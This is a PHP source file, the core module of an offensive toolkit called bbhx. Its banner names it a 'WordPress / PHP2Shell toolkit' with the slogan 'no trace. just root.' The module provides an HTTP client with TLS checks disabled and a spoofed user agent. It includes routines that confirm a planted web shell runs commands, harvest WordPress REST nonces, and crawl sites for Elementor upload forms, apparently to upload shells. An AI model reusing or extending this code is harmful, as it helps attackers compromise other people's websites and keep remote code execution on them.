<?php
/**
 * bbhx — core
 * helpers, output berwarna, class Http, state/verify, page helper
 *
 * Pecahan dari bbhx.php (monolith). Di-require oleh bbhx.php.
 */

// ------------------------------------------------------------------ helpers
function has($hay, $needle) {
    return $hay !== null && $hay !== false && strpos((string) $hay, (string) $needle) !== false;
}
function starts_with($s, $p) {
    return strncmp((string) $s, (string) $p, strlen((string) $p)) === 0;
}
/** list option: "a,b,c" atau "@file.txt" */
function arr($v) {
    $v = trim((string) $v);
    if ($v === '') return [];
    if (starts_with($v, '@')) {
        $f = substr($v, 1);
        if (!is_file($f)) { fwrite(STDERR, "file tidak ditemukan: $f\n"); exit(1); }
        $lines = file($f, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
        $out = [];
        foreach ($lines as $l) { $l = trim($l); if ($l !== '' && $l[0] !== '#') $out[] = $l; }
        return $out;
    }
    $out = [];
    foreach (explode(',', $v) as $x) { $x = trim($x); if ($x !== '') $out[] = $x; }
    return $out;
}
function record($k, $v) { global $G; $G['data'][$k] = $v; }

// ------------------------------------------------------------------ output (tema: blood & neon)
/**
 * Warna tema "blood & neon" (256-color).
 * r=merah darah, R=crimson gelap, g=hijau toxic, y=belerang, c=cyan neon, w=tulang,
 * br=abu, B=putih bold, blood=merah gelap, eye=merah menyala, toxic=hijau menyala, bone=tulang terang, ash=debu.
 */
function col($s, $c) {
    global $G;
    if (!$G['color']) return (string) $s;
    static $map = [
        'r' => '1;38;5;196', 'R' => '1;38;5;160', 'g' => '1;38;5;46', 'y' => '1;38;5;214',
        'b' => '38;5;33', 'm' => '38;5;201', 'c' => '1;38;5;51', 'w' => '38;5;231',
        'br' => '38;5;240', 'B' => '1;97',
        'blood' => '1;38;5;88', 'eye' => '1;38;5;196', 'toxic' => '1;38;5;82',
        'bone' => '38;5;255', 'ash' => '38;5;243',
    ];
    $code = $map[$c] ?? '0';
    return "\033[" . $code . 'm' . $s . "\033[0m";
}
function say($tag, $msg, $c = 'w') { global $G; if ($G['json']) return; fwrite(STDOUT, $tag . ' ' . col($msg, $c) . PHP_EOL); }
function ok($m)   { say(col('  [+]', 'g'), $m, 'toxic'); }
function info($m) { say(col('  [*]', 'c'), $m, 'bone'); }
function warn($m) { say(col('  [!]', 'y'), $m, 'y'); }
function bad($m)  { say(col('  [-]', 'r'), $m, 'r'); }
function dim($m)  { say(col('    ·', 'ash'), $m, 'br'); }
function dbg($m)  { global $G; if ($G['debug']) fwrite(STDERR, col('[dbg] ' . $m, 'br') . PHP_EOL); }

/** header seksi: "▓▒░ TITLE ░▒▓ ────────" (string, tanpa newline). */
function head_text($m) {
    $t = (string) $m;
    $plain = '  ▓▒░ ' . $t . ' ░▒▓ ';
    $pad = max(4, 76 - strlen($plain));
    return col('  ▓▒░ ', 'R') . col($t, 'r') . col(' ░▒▓ ', 'R') . col(str_repeat('─', $pad), 'blood');
}
function head($m) {
    global $G;
    if ($G['json']) return;
    fwrite(STDOUT, PHP_EOL . head_text($m) . PHP_EOL);
}

/** logo BBHX (ANSI Shadow, tanpa warna). */
function bbhx_logo_lines() {
    return [
        '██████╗ ██████╗ ██╗  ██╗██╗  ██╗',
        '██╔══██╗██╔══██╗██║  ██║╚██╗██╔╝',
        '██████╔╝██████╔╝███████║ ╚███╔╝ ',
        '██╔══██╗██╔══██╗██╔══██║ ██╔██╗ ',
        '██████╔╝██████╔╝██║  ██║██╔╝ ██╗',
        '╚═════╝ ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝',
    ];
}

/** tengkorak ASCII (segmen [warna, teks]) — mata merah menyala. */
function bbhx_skull_lines() {
    return [
        [['R', '        ▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄']],
        [['R', '      ▄██████████████████████████████████▄']],
        [['R', '     ██████████████████████████████████████']],
        [['R', '     ██████  '], ['blood', '▄▄▄▄▄'], ['R', '  ██████  '], ['blood', '▄▄▄▄▄'], ['R', '  ██████']],
        [['R', '     ██████  '], ['eye', '█████'], ['R', '  ██████  '], ['eye', '█████'], ['R', '  ██████']],
        [['R', '     ██████  '], ['blood', '▀▀▀▀▀'], ['R', '  ██████  '], ['blood', '▀▀▀▀▀'], ['R', '  ██████']],
        [['R', '      ████████████████▄▄▄▄████████████████']],
        [['R', '       ██████████████████████████████████']],
        [['R', '        ████▀█▀█▀█▀████▀█▀█▀█▀████████']],
        [['R', '         ▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀']],
    ];
}

/** banner pembuka. $skull=true buat usage/help (tengkorak + logo), false buat startup (logo doang). */
function bbhx_banner($skull = false) {
    global $G;
    if ($G['json']) return '';
    $o = PHP_EOL;
    if ($skull) {
        foreach (bbhx_skull_lines() as $segs) {
            $o .= '  ';
            foreach ($segs as $s) $o .= col($s[1], $s[0]);
            $o .= PHP_EOL;
        }
        $o .= PHP_EOL;
    }
    foreach (bbhx_logo_lines() as $i => $l) {
        $o .= '          ' . col($l, $i === 5 ? 'blood' : 'r') . PHP_EOL;
    }
    $o .= '          ' . col('▓▒░ ', 'R') . col('W O R D P R E S S  /  P H P 2 S H E L L  T O O L K I T', 'toxic') . col(' ░▒▓', 'R') . PHP_EOL;
    $o .= '          ' . col('v' . BBHX_VERSION . ' ', 'y') . col('// no trace. just root.', 'br') . PHP_EOL . PHP_EOL;
    return $o;
}

/** kotak alert dobel (string). */
function bbhx_box_text($title, array $rows = [], $c = 'g') {
    $inner = 76;
    $fit = function ($txt) use ($inner) {
        $txt = (string) $txt;
        if (strlen($txt) > $inner - 2) $txt = substr($txt, 0, $inner - 6) . '...';
        return $txt . str_repeat(' ', max(0, $inner - 2 - strlen($txt)));
    };
    $out = PHP_EOL . col('  ╔' . str_repeat('═', $inner) . '╗', $c) . PHP_EOL;
    $tp = '>> ' . strtoupper((string) $title);
    $out .= col('  ║ ', $c) . col($fit($tp), 'toxic') . col(' ║', $c) . PHP_EOL;
    $out .= col('  ╟' . str_repeat('─', $inner) . '╢', $c) . PHP_EOL;
    foreach ($rows as $k => $v) {
        $txt = is_int($k) ? (string) $v : sprintf('%-8s : %s', $k, $v);
        $out .= col('  ║ ', $c) . col($fit($txt), 'bone') . col(' ║', $c) . PHP_EOL;
    }
    $out .= col('  ╚' . str_repeat('═', $inner) . '╝', $c) . PHP_EOL;
    return $out;
}
/** kotak alert dobel: bbhx_box('ACCESS GRANTED', ['shell' => $url, ...], 'g'|'r'). */
function bbhx_box($title, array $rows = [], $c = 'g') {
    global $G;
    if ($G['json']) return;
    fwrite(STDOUT, bbhx_box_text($title, $rows, $c));
}

// ------------------------------------------------------------------ HTTP
class Http {
    public $base;
    public $cookieFile;
    public $ua;
    public $timeout;

    public function __construct($base, $timeout = 20, $ua = '') {
        $this->base = rtrim($base, '/');
        $this->timeout = max(5, (int) $timeout);
        $this->ua = $ua !== '' ? $ua
            : 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36';
        $this->cookieFile = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_' . md5($this->base) . '.jar';
        @unlink($this->cookieFile);
    }

    public function u($path) { return $this->base . '/' . ltrim((string) $path, '/'); }

    /** URL relatif (mis. hasil elFinder "/wp-content/plugins/.../lib/php/../files/x.php") -> absolut + rapikan ".." */
    public function abs($url) {
        $url = (string) $url;
        if ($url === '') return '';
        if (preg_match('#^https?://#i', $url)) return preg_replace('#/[^/]+/\.\./#', '/', $url);
        $url = preg_replace('#/[^/]+/\.\./#', '/', $url);
        if ($url[0] === '/') {
            $p = parse_url($this->base);
            $origin = ($p['scheme'] ?? 'http') . '://' . ($p['host'] ?? '') . (isset($p['port']) ? ':' . $p['port'] : '');
            return $origin . $url;
        }
        return $this->base . '/' . ltrim($url, '/');
    }

    public function reset_cookies() { @unlink($this->cookieFile); }

    public function has_cookie($needle) {
        if (!is_file($this->cookieFile)) return false;
        foreach (file($this->cookieFile, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES) as $line) {
            if ($line === '') continue;
            if ($line[0] === '#') {
                if (starts_with($line, '#HttpOnly_')) $line = substr($line, 1);
                else continue;
            }
            $parts = explode("\t", $line);
            if (count($parts) >= 7 && has($parts[5], $needle)) return true;
        }
        return false;
    }

    public function request($url, $post = null, $files = null, $headers = []) {
        $ch = curl_init();
        $hdrs = [];
        curl_setopt($ch, CURLOPT_HEADERFUNCTION, function ($ch, $h) use (&$hdrs) {
            $p = explode(':', $h, 2);
            if (count($p) === 2) $hdrs[strtolower(trim($p[0]))] = trim($p[1]);
            return strlen($h);
        });
        curl_setopt_array($ch, [
            CURLOPT_URL            => $url,
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_FOLLOWLOCATION => true,
            CURLOPT_MAXREDIRS      => 10,
            CURLOPT_TIMEOUT        => $this->timeout,
            CURLOPT_CONNECTTIMEOUT => min(10, $this->timeout),
            CURLOPT_USERAGENT      => $this->ua,
            CURLOPT_COOKIEJAR      => $this->cookieFile,
            CURLOPT_COOKIEFILE     => $this->cookieFile,
            CURLOPT_ENCODING       => '',
            CURLOPT_SSL_VERIFYPEER => false,
            CURLOPT_SSL_VERIFYHOST => 0,
            CURLOPT_HTTPHEADER     => array_values(array_filter($headers)),
        ]);
        if ($post !== null) {
            curl_setopt($ch, CURLOPT_POST, true);
            curl_setopt($ch, CURLOPT_POSTFIELDS, $post);
        }
        if ($files !== null) {
            curl_setopt($ch, CURLOPT_POST, true);
            curl_setopt($ch, CURLOPT_POSTFIELDS, $files);
        }
        $t0     = microtime(true);
        $resp   = curl_exec($ch);
        $t1     = microtime(true);
        $code   = (int) curl_getinfo($ch, CURLINFO_RESPONSE_CODE);
        $effUrl = (string) curl_getinfo($ch, CURLINFO_EFFECTIVE_URL);
        $err    = curl_error($ch);
        curl_close($ch);
        if ($resp === false) {
            dbg("curl error: $err ($url)");
            return ['code' => 0, 'body' => '', 'headers' => $hdrs, 'url' => $effUrl ?: $url, 'error' => $err, 't0' => $t0, 't1' => $t1, 'time' => $t1 - $t0];
        }
        return ['code' => $code, 'body' => $resp, 'headers' => $hdrs, 'url' => $effUrl ?: $url, 'error' => null, 't0' => $t0, 't1' => $t1, 'time' => $t1 - $t0];
    }
}


// ------------------------------------------------------------------ state & verify
function state_file($base) { return sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_state_' . md5($base) . '.json'; }
function load_state($base) {
    $f = state_file($base);
    if (!is_file($f)) return [];
    $j = json_decode((string) file_get_contents($f), true);
    return is_array($j) ? $j : [];
}
function save_state($base, array $s) {
    file_put_contents(state_file($base), json_encode($s, JSON_PRETTY_PRINT));
}

/**
 * Probe verify shell v4: aksi `php` + marker acak yang GAK muncul di request (base64 doang).
 * Halaman 404/soft-404 yang cuma mantulin URL/query (`?bbhx=echo BBHX_OK`) gak bisa lolos.
 * Return ['url' => <url aksi php>, 'token' => <marker yang harus muncul di body>].
 */
function verify_shell_probe(Http $h, $url) {
    $tok = 'BBHX_OK_' . bin2hex(random_bytes(5));
    $code = 'echo ' . var_export($tok, true) . ';';
    return [
        'url'   => shell_url_action($url, 'php', ['c' => base64_encode($code)]),
        'token' => $tok,
    ];
}

/** Body balasan verify shell lama (v1/v2/v3, raw `echo BBHX_OK`): wajib output polos, bukan halaman HTML yang mantulin query. */
function verify_shell_body_ok($body) {
    $b = trim((string) $body);
    if ($b === 'BBHX_OK') return true;
    return strpos($b, 'BBHX_OK') === 0 && strlen($b) < 200 && !has($b, '<') && stripos($b, 'bbhx=') === false;
}

function verify_shell(Http $h, $url) {
    if (!$url) return false;
    // 1) shell v4: aksi php + token acak (token gak ada di URL -> aman dari 404 page yang mantulin query)
    $p = verify_shell_probe($h, $url);
    $r = $h->request($p['url']);
    if ($r['code'] === 200 && has($r['body'], $p['token'])) return true;
    // 2) fallback shell lama: raw echo BBHX_OK, body wajib polos
    $r2 = $h->request($url . (has($url, '?') ? '&' : '?') . 'bbhx=' . urlencode('echo BBHX_OK'));
    return $r2['code'] === 200 && verify_shell_body_ok($r2['body']);
}

function get_rest_nonce(Http $h) {
    $r = $h->request($h->u('/wp-admin/'));
    if ($r['code'] === 200 && preg_match('/"nonce"\s*:\s*"([a-f0-9]+)"/', $r['body'], $m)) return $m[1];
    $r2 = $h->request($h->u('/wp-admin/admin-ajax.php?action=rest-nonce'));
    if ($r2['code'] === 200 && preg_match('/^[a-f0-9]{4,}$/', trim($r2['body']))) return trim($r2['body']);
    return null;
}


function bbhx_fetch_page(Http $h, $url) {
    static $cache = [];
    $key = (string) $url;
    if (!array_key_exists($key, $cache)) $cache[$key] = $h->request($key);
    return $cache[$key];
}

/** daftar URL halaman yg mungkin memuat form Elementor (home, REST pages/posts, link homepage, sitemap) */
function bbhx_page_urls(Http $h, $max = 40) {
    $urls = [];
    $add = function ($u) use (&$urls, $h, $max) {
        if (count($urls) >= $max) return;
        $u = html_entity_decode(trim((string) $u), ENT_QUOTES, 'UTF-8');
        if ($u === '') return;
        if (starts_with($u, '/')) $u = $h->abs($u);
        if (!preg_match('#^https?://#i', $u)) return;
        $hp = parse_url($h->base); $up = parse_url($u);
        if (strcasecmp($hp['host'] ?? '', $up['host'] ?? '') !== 0) return;
        if (preg_match('#/(wp-admin|wp-content|wp-includes|wp-json|wp-login\.php|xmlrpc\.php|feed)(/|$|\?)#i', $u)) return;
        $urls[$u] = true;
    };
    $add($h->base . '/');
    foreach (['pages' => 30, 'posts' => 10] as $type => $n) {
        foreach (['/?rest_route=/wp/v2/' . $type, '/wp-json/wp/v2/' . $type] as $ep) {
            $sep = has($ep, '?') ? '&' : '?';
            $r = $h->request($h->u($ep . $sep . 'per_page=' . $n . '&_fields=id,link'));
            if ($r['code'] !== 200) continue;
            $j = json_decode($r['body'], true);
            if (!is_array($j)) continue;
            foreach ($j as $p) { if (!empty($p['link'])) $add($p['link']); }
            break; // endpoint ini jalan
        }
    }
    if (count($urls) <= 1) {
        // REST mati/diblok -> fallback: link internal di homepage + sitemap
        $home = bbhx_fetch_page($h, $h->base . '/');
        if (preg_match_all('/href=["\']([^"\']+)["\']/i', $home['body'], $m)) {
            foreach ($m[1] as $u) $add($u);
        }
        foreach (['/wp-sitemap.xml', '/sitemap.xml', '/sitemap_index.xml'] as $sm) {
            $r = $h->request($h->u($sm));
            if ($r['code'] === 200 && has($r['body'], '<loc>')) {
                if (preg_match_all('#<loc>\s*([^<\s]+)\s*</loc>#i', $r['body'], $m)) {
                    foreach ($m[1] as $u) $add($u);
                }
                break;
            }
        }
    }
    return array_keys($urls);
}

/** kirim submit form Elementor; $files = ['form_fields[file][1]' => CURLFile|CURLStringFile, ...] */

